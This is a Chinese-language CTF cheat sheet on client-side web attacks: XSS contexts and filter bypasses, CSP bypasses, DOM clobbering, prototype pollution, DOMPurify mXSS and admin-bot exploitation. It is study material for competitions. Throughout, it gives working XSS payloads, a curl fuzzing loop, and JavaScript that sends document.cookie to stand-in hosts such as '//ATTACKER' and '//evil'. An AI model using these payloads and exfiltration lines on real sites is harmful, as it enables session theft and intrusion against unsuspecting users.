---
title: CTF Web - 客户端 XSS、CSP 与 DOM 攻击
categories: ["web"]
topics:
  - XSS
  - CSP
  - DOM clobbering
  - prototype pollution
  - DOMPurify
  - Trusted Types
  - sandbox escape
signals:
  - xss
  - csp
  - nonce
  - dompurify
  - innerHTML
  - document.cookie
  - postMessage
  - trusted-types
load_when: 题目有用户输入回显、admin bot 访问、CSP 头或前端 HTML 渲染，需要 XSS/CSP 绕过/DOM clobbering/prototype pollution 拿 flag。
---

# CTF Web - 客户端 XSS、CSP 与 DOM 攻击

> **适用版本**: Chrome 120–131，Firefox 121–133，DOMPurify 3.x，CSP Level 3，Trusted Types
> **最后更新**: 2026-11-28
> **覆盖**: XSS 上下文与绕过、CSP 策略与绕过、DOM clobbering、原型链污染、DOMPurify/mXSS、admin bot 利用
> **参考**: PortSwigger XSS/CSP, DOMPurify, HackTricks, WHATWG HTML

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [XSS 的三种上下文](#xss-的三种上下文)
  - [HTML 注入与标签绕过](#html-注入与标签绕过)
  - [CSP 结构与绕过](#csp-结构与绕过)
  - [DOM clobbering](#dom-clobbering)
  - [原型链污染](#原型链污染)
  - [DOMPurify 与 mXSS](#dompurify-与-mxss)
  - [Trusted Types 与沙箱](#trusted-types-与沙箱)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

客户端题的入口是“输入被浏览器解析/执行”。CTF 里通常有一个 **admin bot**：提交 URL 后它带着 flag cookie 访问。目标是让 bot 执行 JS 并把 `document.cookie`/页面内容带出来。

五分钟内做完：

1. 看输入回显位置：HTML 正文、属性内、`<script>` 内、URL、`innerHTML`、`document.write`、模板。
2. 看响应头 CSP：`default-src`、`script-src`、`nonce`、`strict-dynamic`、`trusted-types`。
3. 找 bot 代码（`bot.js`/`puppeteer`）：访问哪个 URL、cookie 设置、是否校验域名。
4. 找前端 sink：`innerHTML`、`eval`、`Function`、`postMessage` 监听、`location`。
5. 判断是否有过滤：标签白名单、属性过滤、DOMPurify、转义。

| 现象 | 推断 | 下一步 |
|---|---|---|
| 输入原样进 HTML | 反射 XSS | 构造 `<img onerror>` |
| 输入在 `<script>` 内 | JS 上下文 | 闭合字符串/注释 |
| 有 `nonce` CSP | 需 nonce 或 strict-dynamic 绕过 | 找注入点/nonce 复用 |
| `innerHTML` + DOMPurify | mXSS/原型污染 | 试命名空间/属性绕过 |
| bot 只允许同源 URL | 需 open redirect/XSS | 找跳转或 JSONP |
| 有 `postMessage` 监听 | 消息伪造 | 构造 `postMessage` |
| `document.cookie` 读不到 | HttpOnly | 改用页面内容/CSRF |

## 核心知识点

### XSS 的三种上下文

| 上下文 | 例子 | 突破方式 |
|---|---|---|
| HTML 正文 | `<div>输入</div>` | 注入标签 `<img src=x onerror=...>` |
| HTML 属性 | `<input value="输入">` | 闭合引号 `"><script>` |
| JavaScript | `var x = '输入';` | `';alert(1)//`、`</script>` |
| URL/href | `<a href="输入">` | `javascript:`、`data:` |
| CSS | `style="输入"` | `expression`（旧 IE）、`url()` |

先确认转义规则：`<`/`>`/`"`/`'`/`&` 哪些被编码。编码不全的字符就是突破口。

### HTML 注入与标签绕过

常用 payload：

```html
<img src=x onerror=alert(document.domain)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
```

绕过过滤的思路：

- 大小写/双写：`<ScRiPt>`、`<scr<script>ipt>`；
- 编码：`&#x3c;`、`%3c`、UTF-7（老）；
- 事件属性：`onerror`/`onload`/`ontoggle`/`onfocus`；
- 无交互触发：`<input autofocus onfocus>`、`<svg onload>`；
- 注释/换行：`<img src=x onerror=alert(1)//`。

### CSP 结构与绕过

CSP 头示例：

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-abc123' 'strict-dynamic'; object-src 'none'
```

要点：

- `script-src` 决定 JS 来源；`'unsafe-inline'` 允许内联；`nonce-xxx` 只允许带该 nonce 的脚本。
- `strict-dynamic` 允许由已信任脚本动态创建的脚本，忽略 `self`/白名单。
- `base-uri`/`object-src` 缺失可被 `<base>` 劫持或插件利用。
- `report-uri` 会泄露尝试。

绕过路线：

1. **nonce 复用**：页面反射 nonce，注入 `<script nonce=...>`；
2. **strict-dynamic + 已知脚本**：找能动态插脚本的 gadget（如 JSONP、Angular）；
3. **JSONP 端点**：`<script src="/api?callback=alert(1)//">`；
4. **`base-uri` 缺失**：注入 `<base href="//evil">` 让相对路径脚本加载到攻击者域；
5. **CSP 只在前端**：meta 标签可被注入覆盖。
6. **路径白名单**：`script-src 'self' /static/` 找上传/JSONP。

注意：CSP 不能阻止 `img` 发请求（`img-src` 限制除外），数据外带常用 `<img src=//evil/?c=...>`。

### DOM clobbering

利用 HTML 的“命名访问”：`<form id=x>`、`<img name=x>` 会生成 `window.x`，覆盖 JS 变量。常见目标：

```javascript
if (window.config) { ... }        // 覆盖 config
document.getElementById('x')      // 覆盖返回元素
```

构造：

```html
<form id="config"><input name="url" value="//evil"></form>
<a id="x"></a>
```

多个同名元素会生成 HTMLCollection，可进一步影响 `toString`/`length`。CTF 里常用于“绕过前端校验/改配置”。

### 原型链污染

前端库（lodash、jQuery、mquery）的 `merge`/`extend` 可能被 `__proto__` 污染。入口：

```javascript
merge({}, JSON.parse('{"__proto__":{"isAdmin":true}}'))
```

影响：`Object.prototype.isAdmin = true` 后所有对象都有该属性，绕过权限判断、改模板行为。配合 XSS gadget（如 DOMPurify 配置污染）可放大。

### DOMPurify 与 mXSS

DOMPurify 默认很稳，但历史漏洞多来自：

- **mXSS**：浏览器重新解析后结构变化，`<math><mtext><table><mglyph><style>` 等；
- **命名空间混淆**：`<svg><foreignObject>`；
- **属性/原型污染**：污染 `DOMPurify.sanitize` 的 options；
- **自定义元素**：`is` 属性、`<template>`。

CTF 里通常给一个旧版本，先查版本 CVE，再试公开 payload。

### Trusted Types 与沙箱

Trusted Types 要求 `innerHTML` 赋值必须是 `TrustedHTML`。绕过点：

- 找未强制执行的 sink（`document.write`、`setAttribute`）；
- 用 `TrustedHTML` 的 polyfill 缺陷；
- 沙箱 iframe 的 `allow-scripts` + `allow-same-origin` 组合逃逸。

## 攻击链与解题流程

### Step 1：摸清 bot

读 bot 源码/行为：访问什么 URL、等待多久、cookie 的 domain/path、是否限制协议/域名。bot 的浏览路径决定 payload 放哪。

### Step 2：找注入点

逐参数测试特殊字符，观察响应；用 `"><svg onload=...>` 之类确认上下文。

### Step 3：确认 CSP

看响应头；若 `script-src 'self'`，找 JSONP/上传/静态目录；若有 nonce，找反射点。

### Step 4：构造外带

```javascript
new Image().src = '//attacker/?c=' + encodeURIComponent(document.cookie)
fetch('//attacker', {method:'POST', body: document.cookie})
```

若 bot 不能出网，用“页面内回显 + 让 bot 提交到我们可控的同源接口”。

### Step 5：绕过过滤

按上下文换标签/事件/编码；有 DOMPurify 就查版本与 mXSS；有 CSP 就找 gadget。

### Step 6：提交与验证

把 payload 放进 bot 会访问的 URL；本地先模拟 bot（同 cookie/同 CSP）验证；远程提交后从外带服务收 flag。

## 常见变体与绕过

- **HttpOnly cookie**：读不到 cookie，改为让 bot 执行操作（CSRF）或读页面 secret。
- **bot 只访问同源**：找 open redirect、`window.name`、`postMessage`。
- **CSP 严格**：JSONP、Angular gadget、base-uri。
- **前端框架**：Vue `v-html`、React `dangerouslySetInnerHTML`、Angular 模板注入。
- **Service Worker**：注册 SW 持久化控制。
- **sandbox iframe**：需要 `allow-scripts`，逃逸靠同源。

## 工具与脚本模板

```bash
# 1. 看 CSP
curl -sI 'http://target/' | grep -i content-security-policy

# 2. 快速 fuzz 上下文
for p in '<img src=x onerror=alert(1)>' '"><svg onload=alert(1)>' "';alert(1)//"; do
  curl -s "http://target/?q=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p")" | grep -F "$p"
done
```

```javascript
// 3. 外带
new Image().src = '//ATTACKER/?c=' + encodeURIComponent(document.cookie);
// 4. fetch 外带
fetch('//ATTACKER', {method:'POST', mode:'no-cors', body: document.cookie});
// 5. postMessage 伪造
parent.postMessage({type:'flag', data:'x'}, '*');
```

```html
<!-- 6. DOM clobbering -->
<form id="config"><input name="url" value="//evil/x"></form>
<base href="//evil/">
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| payload 不执行 | 被 CSP 拦 | 看 console 报错，换 gadget |
| bot 不访问 | URL 校验/协议限制 | 用同源跳转 |
| cookie 为空 | HttpOnly | 改读页面/CSRF |
| 外带没收到 | bot 无外网 | 用同源接口回显 |
| DOMPurify 过滤 | 版本新 | 查 mXSS/旧版 CVE |
| DOM clobbering 无效 | 属性不可覆盖 | 换 id/name 组合 |

验证：本地用同版本浏览器 + 同 CSP 复现；远程先确认 bot 真的执行了 JS（打时间戳/回显）。

## 进阶方向

- CSP Level 3 的 `strict-dynamic` gadget 挖掘。
- 浏览器 mXSS 解析差异。
- Trusted Types 绕过与 polyfill 缺陷。
- 原型污染到 RCE（Node 侧，见 `knowledge/web-node-python-rce.md`）。
- 浏览器扩展/Electron 的客户端攻击。

## 参考来源

- [PortSwigger XSS](https://portswigger.net/web-security/cross-site-scripting) — 访问于 2026-11-28
- [PortSwigger CSP](https://portswigger.net/web-security/cross-site-scripting/content-security-policy) — 访问于 2026-11-28
- [DOMPurify](https://github.com/cure53/DOMPurify) — 访问于 2026-11-28
- [HackTricks XSS](https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/index.html) — 访问于 2026-11-28
- [MDN CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP) — 访问于 2026-11-28
- [XSStrike](https://github.com/s0md3v/XSStrike) — 访问于 2026-11-28
- [WHATWG HTML 规范](https://html.spec.whatwg.org/multipage/) — 访问于 2026-11-28
- [Securitum DOM clobbering](https://research.securitum.com/) — 访问于 2026-11-28
